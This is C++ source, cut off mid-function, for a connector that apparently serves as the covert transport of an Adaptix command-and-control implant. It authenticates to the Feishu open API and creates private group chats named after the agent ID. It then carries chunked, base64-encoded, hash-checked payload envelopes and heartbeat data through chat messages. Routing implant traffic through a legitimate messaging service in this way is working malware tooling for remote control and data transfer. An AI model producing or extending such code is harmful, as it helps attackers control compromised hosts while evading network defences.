#include "ConnectorFeishuGroupChat.h"
#include "Agent.h"
#include "ApiLoader.h"
#include "Crypt.h"
#include "utils.h"

#include <stdarg.h>

#ifndef TRUE
#define TRUE 1
#endif
#ifndef FALSE
#define FALSE 0
#endif
#ifndef INTERNET_OPEN_TYPE_PRECONFIG
#define INTERNET_OPEN_TYPE_PRECONFIG 0
#define INTERNET_SERVICE_HTTP 3
#define INTERNET_FLAG_RELOAD 0x80000000
#define INTERNET_FLAG_NO_CACHE_WRITE 0x04000000
#define INTERNET_FLAG_NO_COOKIES 0x00080000
#define INTERNET_FLAG_SECURE 0x00800000
#define HTTP_QUERY_STATUS_CODE 19
#define HTTP_QUERY_FLAG_NUMBER 0x20000000
#endif

#define FSGC_LOG_FILE "feishugroupchat_debug.log"
#define FSGC_PROTOCOL "feishugroupchat"
#define FSGC_HOST "open.feishu.cn"
#define FSGC_CHAT_PAGE_SIZE 20
#define FSGC_MESSAGE_PAGE_SIZE 50
#define FSGC_MAX_RECENT_IDS 4096

const ULONG CHUNK_RAW_SIZE = 105207;

static ULONGLONG FSGCTickMillis()
{
	static DWORD previous = 0;
	static ULONGLONG epoch = 0;
	DWORD current = ApiWin->GetTickCount();
	if (current < previous)
		epoch += 0x100000000ULL;
	previous = current;
	return epoch + current;
}

static LONGLONG FSGCParsePositiveDecimal(const CHAR* value)
{
	if (!value || !*value)
		return 0;
	LONGLONG result = 0;
	for (const CHAR* p = value; *p; ++p) {
		if (*p < '0' || *p > '9' || result > 922337203685477580LL)
			return 0;
		result = result * 10 + (*p - '0');
	}
	return result;
}

static BOOL AppendRaw(CHAR* out, ULONG capacity, ULONG* used, const CHAR* value)
{
	ULONG n = TransportStringLength(value);
	if (!out || !used || !value || *used > capacity || n >= capacity - *used)
		return FALSE;
	memcpy(out + *used, value, n);
	*used += n;
	out[*used] = 0;
	return TRUE;
}

void FeishuGroupChatLogWrite(const char* level, const char* format, ...)
{
	HANDLE h = ApiWin->CreateFileA(FSGC_LOG_FILE, 0x00000004, 0x00000001 | 0x00000002,
		NULL, 4, 0x00000080, NULL);
	if (h == INVALID_HANDLE_VALUE)
		return;
	CHAR line[4096] = {0};
	SYSTEMTIME st;
	ApiWin->GetLocalTime(&st);
	int prefix = ApiWin->snprintf(line, sizeof(line),
		"[%04u-%02u-%02u %02u:%02u:%02u] [FeishuGroupChat] [%s] ",
		st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, level);
	if (prefix < 0) {
		ApiNt->NtClose(h);
		return;
	}
	va_list args;
	va_start(args, format);
	int body = ApiWin->vsnprintf(line + prefix, sizeof(line) - prefix - 3, format, args);
	va_end(args);
	if (body < 0)
		body = 0;
	ULONG used = (ULONG)prefix + (ULONG)body;
	if (used > sizeof(line) - 3)
		used = sizeof(line) - 3;
	line[used++] = '\r';
	line[used++] = '\n';
	DWORD written = 0;
	ApiWin->WriteFile(h, line, used, &written, NULL);
	ApiNt->NtClose(h);
}

typedef struct {
	DWORD h[8];
	BYTE block[64];
	ULONGLONG bits;
	ULONG used;
} FSGCSHA256;

static DWORD Ror32(DWORD x, DWORD n) { return (x >> n) | (x << (32 - n)); }
static void SHA256Block(FSGCSHA256* s, const BYTE* b)
{
	static const DWORD k[64] = {
		0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
		0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
		0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
		0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
		0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
		0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
		0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
		0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
	};
	DWORD w[64];
	for (ULONG i=0;i<16;i++) w[i]=((DWORD)b[i*4]<<24)|((DWORD)b[i*4+1]<<16)|((DWORD)b[i*4+2]<<8)|b[i*4+3];
	for (ULONG i=16;i<64;i++) {
		DWORD x=Ror32(w[i-15],7)^Ror32(w[i-15],18)^(w[i-15]>>3);
		DWORD y=Ror32(w[i-2],17)^Ror32(w[i-2],19)^(w[i-2]>>10);
		w[i]=w[i-16]+x+w[i-7]+y;
	}
	DWORD a=s->h[0],c=s->h[1],d=s->h[2],e=s->h[3],f=s->h[4],g=s->h[5],h=s->h[6],q=s->h[7];
	for (ULONG i=0;i<64;i++) {
		DWORD s1=Ror32(f,6)^Ror32(f,11)^Ror32(f,25), ch=(f&g)^((~f)&h);
		DWORD t1=q+s1+ch+k[i]+w[i], s0=Ror32(a,2)^Ror32(a,13)^Ror32(a,22), maj=(a&c)^(a&d)^(c&d);
		DWORD t2=s0+maj; q=h; h=g; g=f; f=e+t1; e=d; d=c; c=a; a=t1+t2;
	}
	s->h[0]+=a;s->h[1]+=c;s->h[2]+=d;s->h[3]+=e;s->h[4]+=f;s->h[5]+=g;s->h[6]+=h;s->h[7]+=q;
}
static void SHA256Init(FSGCSHA256* s)
{
	DWORD initial[8]={0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19};
	memcpy(s->h,initial,sizeof(initial));s->bits=0;s->used=0;
}
static void SHA256Update(FSGCSHA256* s,const BYTE* p,ULONG n)
{
	s->bits+=(ULONGLONG)n*8;
	while(n){ULONG take=64-s->used;if(take>n)take=n;memcpy(s->block+s->used,p,take);s->used+=take;p+=take;n-=take;if(s->used==64){SHA256Block(s,s->block);s->used=0;}}
}
static void SHA256Finish(FSGCSHA256* s,BYTE out[32])
{
	ULONGLONG bits=s->bits;BYTE one=0x80,zero=0;SHA256Update(s,&one,1);while(s->used!=56)SHA256Update(s,&zero,1);
	BYTE length[8];for(ULONG i=0;i<8;i++)length[7-i]=(BYTE)(bits>>(i*8));SHA256Update(s,length,8);
	for(ULONG i=0;i<8;i++){out[i*4]=(BYTE)(s->h[i]>>24);out[i*4+1]=(BYTE)(s->h[i]>>16);out[i*4+2]=(BYTE)(s->h[i]>>8);out[i*4+3]=(BYTE)s->h[i];}
}
static void SHA256Hex(const BYTE* p,ULONG n,CHAR out[65])
{
	static const CHAR* digits="0123456789abcdef";FSGCSHA256 s;BYTE digest[32];SHA256Init(&s);if(p&&n)SHA256Update(&s,p,n);SHA256Finish(&s,digest);
	for(ULONG i=0;i<32;i++){out[i*2]=digits[digest[i]>>4];out[i*2+1]=digits[digest[i]&15];}out[64]=0;
}
static BOOL ConstantHexEqual(const CHAR* a,const CHAR* b)
{
	if(!a||!b||TransportStringLength(a)!=64||TransportStringLength(b)!=64)return FALSE;BYTE diff=0;for(ULONG i=0;i<64;i++)diff|=(BYTE)(a[i]^b[i]);return diff==0;
}

static void FormatRFC3339(CHAR out[32], BOOL tomorrow)
{
	FILETIME ft;SYSTEMTIME st;ApiWin->GetSystemTimeAsFileTime(&ft);
	ULARGE_INTEGER q;q.LowPart=ft.dwLowDateTime;q.HighPart=ft.dwHighDateTime;if(tomorrow)q.QuadPart+=24ULL*60ULL*60ULL*10000000ULL;
	ft.dwLowDateTime=q.LowPart;ft.dwHighDateTime=q.HighPart;FileTimeToSystemTime(&ft,&st);
	ApiWin->snprintf(out,32,"%04u-%02u-%02uT%02u:%02u:%02uZ",st.wYear,st.wMonth,st.wDay,st.wHour,st.wMinute,st.wSecond);
}

static CHAR* BuildEnvelopeJSON(const FSGCEnvelope* e)
{
	ULONG cap=MAX_ENVELOPE_PARSE_SIZE;CHAR* out=(CHAR*)ApiWin->LocalAlloc(LPTR,cap);if(!out)return NULL;ULONG n=0;CHAR number[96];
	#define RAW(v) do{if(!AppendRaw(out,cap,&n,v)){ApiWin->LocalFree(out);return NULL;}}while(0)
	#define ESC(v) do{if(!TransportJsonAppendEscaped(out,cap,&n,(v)?(v):"")){ApiWin->LocalFree(out);return NULL;}}while(0)
	RAW("{\"v\":1,\"protocol\":\"");ESC(e->protocol);RAW("\",\"listener_id\":\"");ESC(e->listener_id);
	ApiWin->snprintf(number,sizeof(number),"\",\"generation\":%lu,\"agent_id\":\"",e->generation);RAW(number);ESC(e->agent_id);
	RAW("\",\"direction\":\"");ESC(e->direction);RAW("\",\"created_by\":\"");ESC(e->created_by);RAW("\",\"kind\":\"");ESC(e->kind);
	RAW("\",\"msg_id\":\"");ESC(e->msg_id);RAW("\",\"correlation_id\":");if(e->correlation_id){RAW("\"");ESC(e->correlation_id);RAW("\"");}else RAW("null");
	RAW(",\"created_at\":\"");ESC(e->created_at);RAW("\",\"expires_at\":\"");ESC(e->expires_at);
	ApiWin->snprintf(number,sizeof(number),"\",\"chunk_index\":%lu,\"chunk_total\":%lu,\"payload_size\":%llu,\"chunk_size\":%lu,",
		e->chunk_index,e->chunk_total,e->payload_size,e->chunk_size);RAW(number);
	RAW("\"encoding\":\"base64\",\"payload_sha256\":\"");ESC(e->payload_sha256);RAW("\",\"chunk_sha256\":\"");ESC(e->chunk_sha256);
	RAW("\",\"data\":\"");ESC(e->data);RAW("\"}");
	#undef RAW
	#undef ESC
	return out;
}

static CHAR* BuildTextContent(const CHAR* envelope_json)
{
	ULONG cap=TransportStringLength(envelope_json)*2+64;CHAR* out=(CHAR*)ApiWin->LocalAlloc(LPTR,cap);if(!out)return NULL;ULONG n=0;
	if(!AppendRaw(out,cap,&n,"{\"text\":\"")||!TransportJsonAppendEscaped(out,cap,&n,envelope_json)||!AppendRaw(out,cap,&n,"\"}")){ApiWin->LocalFree(out);return NULL;}return out;
}

static void NewLogicalID(CHAR out[33])
{
	ApiWin->snprintf(out,33,"%08x%08x%08x%08x",GenerateRandom32(),GenerateRandom32(),GenerateRandom32(),GenerateRandom32());
}
static void UUIDFor(const CHAR* logical,ULONG index,CHAR out[48])
{
	FSGCSHA256 s;BYTE digest[32];static const CHAR*d="0123456789abcdef";SHA256Init(&s);SHA256Update(&s,(BYTE*)logical,TransportStringLength(logical));SHA256Update(&s,(BYTE*)&index,sizeof(index));SHA256Finish(&s,digest);
	memcpy(out,"fsgc-",5);for(ULONG i=0;i<16;i++){out[5+i*2]=d[digest[i]>>4];out[6+i*2]=d[digest[i]&15];}out[37]=0;
}

ConnectorFeishuGroupChat::ConnectorFeishuGroupChat()
{
	app_id=NULL;app_secret=NULL;access_token=NULL;token_issued_ms=token_expiry_ms=0;listener_id=NULL;tenant_key=NULL;agent_id_hex=NULL;
	chat_id=NULL;hello_message_id=NULL;hello_logical_id=NULL;task_correlation_id=NULL;message_page_token=NULL;high_water_time=NULL;high_water_id=NULL;
	generation=1;poll_interval_sec=5;recv_timeout_sec=600;connected=FALSE;active_handshake=FALSE;beat_data=NULL;beat_data_size=0;recv_buffer=NULL;recv_size_val=0;
	chunk_msg_id=NULL;chunk_total=chunk_count=0;chunk_raw_stride=CHUNK_RAW_SIZE;chunk_temp_file=INVALID_HANDLE_VALUE;chunk_temp_path=NULL;
	chunk_seen=NULL;chunk_part_sizes=NULL;chunk_part_hashes=NULL;chunk_object_ids=NULL;chunk_payload_size=0;chunk_payload_sha256=NULL;
	pending_ack_ids=NULL;pending_ack_count=0;recent_physical_ids=NULL;recent_logical_ids=NULL;recent_physical_count=recent_logical_count=0;func=NULL;
	LoadTransport();
	if(func){recent_physical_ids=(CHAR**)ApiWin->LocalAlloc(LPTR,FSGC_MAX_RECENT_IDS*sizeof(CHAR*));recent_logical_ids=(CHAR**)ApiWin->LocalAlloc(LPTR,FSGC_MAX_RECENT_IDS*sizeof(CHAR*));}
	FSGC_INFO("default constructor");
}

ConnectorFeishuGroupChat::~ConnectorFeishuGroupChat(){CloseConnector();}

BOOL ConnectorFeishuGroupChat::LoadTransport()
{
	if(func)return TRUE;func=(FSGCFUNC*)ApiWin->LocalAlloc(LPTR,sizeof(FSGCFUNC));if(!func)return FALSE;
	HMODULE mod=ApiWin->LoadLibraryA("wininet.dll");if(!mod)return FALSE;
	HMODULE kernel=ApiWin->LoadLibraryA("kernel32.dll");if(!kernel)return FALSE;
	func->InternetOpenA=(FSGC_INTERNET_OPEN_A)ApiWin->GetProcAddress(mod,"InternetOpenA");
	func->InternetConnectA=(FSGC_INTERNET_CONNECT_A)ApiWin->GetProcAddress(mod,"InternetConnectA");
	func->HttpOpenRequestA=(FSGC_HTTP_OPEN_REQUEST_A)ApiWin->GetProcAddress(mod,"HttpOpenRequestA");
	func->HttpSendRequestA=(FSGC_HTTP_SEND_REQUEST_A)ApiWin->GetProcAddress(mod,"HttpSendRequestA");
	func->HttpQueryInfoA=(FSGC_HTTP_QUERY_INFO_A)ApiWin->GetProcAddress(mod,"HttpQueryInfoA");
	func->InternetReadFile=(FSGC_INTERNET_READ_FILE)ApiWin->GetProcAddress(mod,"InternetReadFile");
	func->InternetCloseHandle=(FSGC_INTERNET_CLOSE_HANDLE)ApiWin->GetProcAddress(mod,"InternetCloseHandle");
	func->SetFilePointerEx=(FSGC_SET_FILE_POINTER_EX)ApiWin->GetProcAddress(kernel,"SetFilePointerEx");
	func->GetFileSizeEx=(FSGC_GET_FILE_SIZE_EX)ApiWin->GetProcAddress(kernel,"GetFileSizeEx");
	func->FlushFileBuffers=(FSGC_FLUSH_FILE_BUFFERS)ApiWin->GetProcAddress(kernel,"FlushFileBuffers");
	func->MoveFileExA=(FSGC_MOVE_FILE_EX_A)ApiWin->GetProcAddress(kernel,"MoveFileExA");
	return func->InternetOpenA&&func->InternetConnectA&&func->HttpOpenRequestA&&func->HttpSendRequestA&&func->HttpQueryInfoA&&func->InternetReadFile&&func->InternetCloseHandle&&func->SetFilePointerEx&&func->GetFileSizeEx&&func->FlushFileBuffers&&func->MoveFileExA;
}

BOOL ConnectorFeishuGroupChat::ParseProfile(const BYTE* data,ULONG size)
{
	TransportJsonDocument* doc=TransportJsonParsePackedString(data,size,(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);
	if(!doc||!doc->Root){if(doc)TransportJsonFree(doc);return FALSE;}
	const CHAR* id=TransportJsonObjectGetString(doc->Root,"app_id");
	const CHAR* secret=TransportJsonObjectGetString(doc->Root,"app_secret");
	LONGLONG poll=5,timeout=600;TransportJsonObjectGetInt64(doc->Root,"poll_interval_sec",&poll);TransportJsonObjectGetInt64(doc->Root,"recv_timeout_sec",&timeout);
	CHAR* ownedID=id?TransportStringCopy(id,(TransportLocalAllocFn)ApiWin->LocalAlloc):NULL;
	CHAR* ownedSecret=secret?TransportStringCopy(secret,(TransportLocalAllocFn)ApiWin->LocalAlloc):NULL;
	TransportJsonFree(doc);
	if(!ownedID||!ownedSecret||!TransportStringLength(ownedID)||!TransportStringLength(ownedSecret)||poll<3||poll>60||timeout<600||timeout>3600){if(ownedID)ApiWin->LocalFree(ownedID);if(ownedSecret)ApiWin->LocalFree(ownedSecret);return FALSE;}
	if(app_id)ApiWin->LocalFree(app_id);if(app_secret)ApiWin->LocalFree(app_secret);app_id=ownedID;app_secret=ownedSecret;poll_interval_sec=(ULONG)poll;recv_timeout_sec=(ULONG)timeout;
	return TRUE;
}

BOOL ConnectorFeishuGroupChat::SetProfile(void* profile,BYTE* beat,ULONG beatSize)
{
	typedef struct{ULONG size;BYTE* data;} ProfileGenericFeishuGroupChat;
	ProfileGenericFeishuGroupChat* generic=(ProfileGenericFeishuGroupChat*)profile;
	if(!generic||!generic->data||!generic->size||!this->agent||!this->agent->info||(beatSize&& !beat)||!LoadTransport()){FSGC_ERROR("SetProfile invalid framework inputs");return FALSE;}
	if(!ParseProfile(generic->data,generic->size)){FSGC_ERROR("SetProfile profile JSON rejected");return FALSE;}
	agent_id_hex=(CHAR*)ApiWin->LocalAlloc(LPTR,9);if(!agent_id_hex)return FALSE;ApiWin->snprintf(agent_id_hex,9,"%08x",this->agent->info->agent_id);
	beat_data=(BYTE*)ApiWin->LocalAlloc(LPTR,beatSize?beatSize:1);if(!beat_data)return FALSE;if(beatSize)memcpy(beat_data,beat,beatSize);beat_data_size=beatSize;
	FSGCSHA256 sha;BYTE digest[32],zero=0;static const CHAR*d="0123456789abcdef";SHA256Init(&sha);SHA256Update(&sha,(BYTE*)FSGC_PROTOCOL,TransportStringLength(FSGC_PROTOCOL));SHA256Update(&sha,&zero,1);SHA256Update(&sha,(BYTE*)app_id,TransportStringLength(app_id));SHA256Finish(&sha,digest);
	listener_id=(CHAR*)ApiWin->LocalAlloc(LPTR,33);if(!listener_id)return FALSE;for(ULONG i=0;i<16;i++){listener_id[i*2]=d[digest[i]>>4];listener_id[i*2+1]=d[digest[i]&15];}listener_id[32]=0;
	LoadCheckpoint();FSGC_INFO("SetProfile agent=%s beat_size=%lu chunk_raw=%u",agent_id_hex,beatSize,CHUNK_RAW_SIZE);return TRUE;
}

BOOL ConnectorFeishuGroupChat::HttpRequest(const CHAR* method,const CHAR* path,const CHAR* body,BOOL include_auth,BYTE** response,ULONG* response_size,DWORD* status,BOOL retry_auth)
{
	if(!method||!path||!response||!response_size||!status||!LoadTransport())return FALSE;*response=NULL;*response_size=0;*status=0;
	const CHAR* host=FSGC_HOST;INTERNET_PORT port=443;DWORD flags=INTERNET_FLAG_SECURE|INTERNET_FLAG_RELOAD|INTERNET_FLAG_NO_CACHE_WRITE|INTERNET_FLAG_NO_COOKIES;
#if defined(LLMCC_E2E_MOCK_PORT)
	const CHAR* mockOriginPrefix="http://127.0.0.1:";
	(void)mockOriginPrefix;
	host="127.0.0.1";port=(INTERNET_PORT)LLMCC_E2E_MOCK_PORT;flags=INTERNET_FLAG_RELOAD|INTERNET_FLAG_NO_CACHE_WRITE|INTERNET_FLAG_NO_COOKIES;
#endif
	for(ULONG attempt=0;attempt<2;attempt++){
		HINTERNET session=func->InternetOpenA("Adaptix-FeishuGroupChat/1",INTERNET_OPEN_TYPE_PRECONFIG,NULL,NULL,0);if(!session)return FALSE;
		HINTERNET conn=func->InternetConnectA(session,host,port,NULL,NULL,INTERNET_SERVICE_HTTP,0,0);if(!conn){func->InternetCloseHandle(session);return FALSE;}
		LPCSTR accepts[]={"application/json",NULL};HINTERNET req=func->HttpOpenRequestA(conn,method,path,NULL,NULL,accepts,flags,0);
		if(!req){func->InternetCloseHandle(conn);func->InternetCloseHandle(session);return FALSE;}
		CHAR headers[8192]={0};ULONG hn=0;AppendRaw(headers,sizeof(headers),&hn,"Content-Type: application/json; charset=utf-8\r\n");
		if(include_auth&&access_token){AppendRaw(headers,sizeof(headers),&hn,"Authorization: Bearer ");AppendRaw(headers,sizeof(headers),&hn,access_token);AppendRaw(headers,sizeof(headers),&hn,"\r\n");}
		BOOL ok=func->HttpSendRequestA(req,headers,hn,(LPVOID)body,body?TransportStringLength(body):0);DWORD sc=0,sl=sizeof(sc),idx=0;if(ok)func->HttpQueryInfoA(req,HTTP_QUERY_STATUS_CODE|HTTP_QUERY_FLAG_NUMBER,&sc,&sl,&idx);
		ULONG cap=8192,used=0;BYTE* out=(BYTE*)ApiWin->LocalAlloc(LPTR,cap);if(!out)ok=FALSE;
		while(ok){BYTE block[8192];DWORD got=0;if(!func->InternetReadFile(req,block,sizeof(block),&got)){ok=FALSE;break;}if(!got)break;
			if(got>MAX_HTTP_RESPONSE_SIZE-used-1){ok=FALSE;break;}if(used+got+1>cap){ULONG next=cap;while(next<used+got+1&&next<=MAX_HTTP_RESPONSE_SIZE/2)next*=2;if(next<used+got+1||next>MAX_HTTP_RESPONSE_SIZE){ok=FALSE;break;}BYTE* grown=(BYTE*)ApiWin->LocalAlloc(LPTR,next);if(!grown){ok=FALSE;break;}if(used)memcpy(grown,out,used);ApiWin->LocalFree(out);out=grown;cap=next;}memcpy(out+used,block,got);used+=got;}
		if(out)out[used]=0;func->InternetCloseHandle(req);func->InternetCloseHandle(conn);func->InternetCloseHandle(session);*status=sc;
		if(!ok){if(out)ApiWin->LocalFree(out);FSGC_ERROR("HTTP %s read failed bytes=%lu limit=%u",method,used,MAX_HTTP_RESPONSE_SIZE);return FALSE;}
		if(sc==401&&include_auth&&retry_auth&&attempt==0){ApiWin->LocalFree(out);if(!RefreshAccessToken(TRUE))return FALSE;continue;}
		if((sc==429||sc>=500)&&attempt==0){ApiWin->LocalFree(out);ApiWin->Sleep(sc==429?1000:500);continue;}
		*response=out;*response_size=used;FSGC_DEBUG("HTTP %s status=%lu bytes=%lu",method,sc,used);return TRUE;
	}
	return FALSE;
}

BOOL ConnectorFeishuGroupChat::RefreshAccessToken(BOOL force)
{
	ULONGLONG now=FSGCTickMillis();if(!force&&access_token&&token_expiry_ms>now+60000){ULONGLONG lifetime=token_expiry_ms-token_issued_ms,trigger=token_issued_ms+(lifetime*8)/10,early=token_expiry_ms>300000?token_expiry_ms-300000:token_issued_ms;if(early<trigger)trigger=early;if(now<trigger)return TRUE;}
	ULONG cap=TransportStringLength(app_id)*2+TransportStringLength(app_secret)*2+128;CHAR* body=(CHAR*)ApiWin->LocalAlloc(LPTR,cap);if(!body)return FALSE;ULONG n=0;
	AppendRaw(body,cap,&n,"{\"app_id\":\"");TransportJsonAppendEscaped(body,cap,&n,app_id);AppendRaw(body,cap,&n,"\",\"app_secret\":\"");TransportJsonAppendEscaped(body,cap,&n,app_secret);AppendRaw(body,cap,&n,"\"}");
	BYTE* response=NULL;ULONG size=0;DWORD status=0;BOOL sent=HttpRequest("POST","/open-apis/auth/v3/tenant_access_token/internal",body,FALSE,&response,&size,&status,FALSE);ApiWin->LocalFree(body);if(!sent)return FALSE;
	TransportJsonDocument* doc=TransportJsonParse(response,size,(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);ApiWin->LocalFree(response);if(!doc||!doc->Root){if(doc)TransportJsonFree(doc);return FALSE;}
	LONGLONG code=-1,expire=0;TransportJsonObjectGetInt64(doc->Root,"code",&code);TransportJsonObjectGetInt64(doc->Root,"expire",&expire);const CHAR* token=TransportJsonObjectGetString(doc->Root,"tenant_access_token");
	CHAR* owned=token?TransportStringCopy(token,(TransportLocalAllocFn)ApiWin->LocalAlloc):NULL;TransportJsonFree(doc);
	if(status!=200||code!=0||!owned||!TransportStringLength(owned)||expire<=0){if(owned)ApiWin->LocalFree(owned);FSGC_ERROR("token exchange rejected status=%lu code=%lld",status,code);return FALSE;}
	if(access_token)ApiWin->LocalFree(access_token);access_token=owned;token_issued_ms=FSGCTickMillis();token_expiry_ms=token_issued_ms+(ULONGLONG)expire*1000ULL;FSGC_INFO("token refreshed expires_in=%lld",expire);return TRUE;
}

BOOL ConnectorFeishuGroupChat::EnsureAuthenticated(){return RefreshAccessToken(FALSE);}

static BOOL BusinessOK(TransportJsonValue* root,DWORD status)
{
	LONGLONG code=-1;if(!root||!TransportJsonObjectGetInt64(root,"code",&code))return FALSE;return status>=200&&status<300&&code==0;
}

BOOL ConnectorFeishuGroupChat::ListChats(CHAR*** out_ids,ULONG* out_count)
{
	if(!out_ids||!out_count)return FALSE;*out_ids=NULL;*out_count=0;CHAR** ids=(CHAR**)ApiWin->LocalAlloc(LPTR,256*sizeof(CHAR*));if(!ids)return FALSE;
	CHAR expected[128];ApiWin->snprintf(expected,sizeof(expected),"fsgc1-a-%s-g-%lu",agent_id_hex,generation);CHAR* cursor=NULL;CHAR* seen[64]={0};ULONG seen_count=0;BOOL ok=TRUE;
	for(ULONG page=0;page<64&&ok;page++){
		CHAR path[3072];if(cursor){CHAR* encoded=TransportUrlEncode(cursor,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(!encoded){ok=FALSE;break;}ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/chats?page_size=20&types=group&page_token=%s",encoded);ApiWin->LocalFree(encoded);}else ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/chats?page_size=20&types=group");
		BYTE* response=NULL;ULONG size=0;DWORD status=0;if(!HttpRequest("GET",path,NULL,TRUE,&response,&size,&status,TRUE)){ok=FALSE;break;}
		TransportJsonDocument* doc=TransportJsonParse(response,size,(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);ApiWin->LocalFree(response);if(!doc||!doc->Root||!BusinessOK(doc->Root,status)){if(doc)TransportJsonFree(doc);ok=FALSE;break;}
		TransportJsonValue* data=TransportJsonObjectGet(doc->Root,"data");TransportJsonValue* items=data?TransportJsonObjectGet(data,"items"):NULL;LONGLONG count=items?TransportJsonArraySize(items):0;
		for(LONGLONG i=0;i<count&&*out_count<256;i++){TransportJsonValue* item=TransportJsonArrayGet(items,(ULONG)i);const CHAR* id=TransportJsonObjectGetString(item,"chat_id");const CHAR* name=TransportJsonObjectGetString(item,"name");if(id&&name&&TransportStringEqual(name,expected)){CHAR* tenant=NULL;if(GetAndVerifyChat(id,&tenant)){ids[*out_count]=TransportStringCopy(id,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(ids[*out_count])(*out_count)++;if(tenant){if(!tenant_key)tenant_key=tenant;else ApiWin->LocalFree(tenant);}}}}
		BOOL more=FALSE;TransportJsonObjectGetBool(data,"has_more",&more);const CHAR* next=data?TransportJsonObjectGetString(data,"page_token"):NULL;CHAR* next_owned=next?TransportStringCopy(next,(TransportLocalAllocFn)ApiWin->LocalAlloc):NULL;TransportJsonFree(doc);
		if(cursor){ApiWin->LocalFree(cursor);cursor=NULL;}if(!more){if(next_owned)ApiWin->LocalFree(next_owned);break;}if(!next_owned||!TransportStringLength(next_owned)){if(next_owned)ApiWin->LocalFree(next_owned);ok=FALSE;break;}
		for(ULONG i=0;i<seen_count;i++)if(TransportStringEqual(seen[i],next_owned))ok=FALSE;if(!ok){ApiWin->LocalFree(next_owned);break;}if(seen_count<64)seen[seen_count++]=TransportStringCopy(next_owned,(TransportLocalAllocFn)ApiWin->LocalAlloc);cursor=next_owned;
	}
	if(cursor)ApiWin->LocalFree(cursor);for(ULONG i=0;i<seen_count;i++)if(seen[i])ApiWin->LocalFree(seen[i]);
	if(!ok){for(ULONG i=0;i<*out_count;i++)if(ids[i])ApiWin->LocalFree(ids[i]);ApiWin->LocalFree(ids);*out_count=0;return FALSE;}*out_ids=ids;FSGC_DEBUG("list_chats exact_count=%lu",*out_count);return TRUE;
}

BOOL ConnectorFeishuGroupChat::GetAndVerifyChat(const CHAR* id,CHAR** out_tenant)
{
	if(out_tenant)*out_tenant=NULL;if(!id)return FALSE;CHAR* encoded=TransportUrlEncode(id,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(!encoded)return FALSE;CHAR path[2048];ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/chats/%s?user_id_type=open_id",encoded);ApiWin->LocalFree(encoded);
	BYTE* response=NULL;ULONG size=0;DWORD status=0;if(!HttpRequest("GET",path,NULL,TRUE,&response,&size,&status,TRUE))return FALSE;
	TransportJsonDocument* doc=TransportJsonParse(response,size,(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);ApiWin->LocalFree(response);if(!doc||!doc->Root||!BusinessOK(doc->Root,status)){if(doc)TransportJsonFree(doc);return FALSE;}
	TransportJsonValue* data=TransportJsonObjectGet(doc->Root,"data");const CHAR* name=data?TransportJsonObjectGetString(data,"name"):NULL;const CHAR* description=data?TransportJsonObjectGetString(data,"description"):NULL;
	const CHAR* mode=data?TransportJsonObjectGetString(data,"chat_mode"):NULL;const CHAR* type=data?TransportJsonObjectGetString(data,"chat_type"):NULL;const CHAR* group=data?TransportJsonObjectGetString(data,"group_message_type"):NULL;const CHAR* state=data?TransportJsonObjectGetString(data,"chat_status"):NULL;const CHAR* tenant=data?TransportJsonObjectGetString(data,"tenant_key"):NULL;
	CHAR expectedName[128],expectedDescription[256];ApiWin->snprintf(expectedName,sizeof(expectedName),"fsgc1-a-%s-g-%lu",agent_id_hex,generation);ApiWin->snprintf(expectedDescription,sizeof(expectedDescription),"fsgc1|listener=%s|agent=%s|generation=%lu",listener_id,agent_id_hex,generation);
	BOOL valid=name&&description&&mode&&type&&group&&TransportStringEqual(name,expectedName)&&TransportStringEqual(description,expectedDescription)&&TransportStringEqual(mode,"group")&&TransportStringEqual(type,"private")&&TransportStringEqual(group,"chat")&&(!state||TransportStringEqual(state,"normal"))&&(!tenant_key||!tenant||TransportStringEqual(tenant_key,tenant));
	if(valid&&out_tenant&&tenant)*out_tenant=TransportStringCopy(tenant,(TransportLocalAllocFn)ApiWin->LocalAlloc);TransportJsonFree(doc);return valid;
}

BOOL ConnectorFeishuGroupChat::CreateChat(CHAR** out_id)
{
	if(!out_id)return FALSE;*out_id=NULL;CHAR name[128],description[256];ApiWin->snprintf(name,sizeof(name),"fsgc1-a-%s-g-%lu",agent_id_hex,generation);ApiWin->snprintf(description,sizeof(description),"fsgc1|listener=%s|agent=%s|generation=%lu",listener_id,agent_id_hex,generation);
	CHAR body[2048]={0};ULONG n=0;AppendRaw(body,sizeof(body),&n,"{\"name\":\"");TransportJsonAppendEscaped(body,sizeof(body),&n,name);AppendRaw(body,sizeof(body),&n,"\",\"description\":\"");TransportJsonAppendEscaped(body,sizeof(body),&n,description);AppendRaw(body,sizeof(body),&n,"\",\"chat_mode\":\"group\",\"chat_type\":\"private\",\"group_message_type\":\"chat\"}");
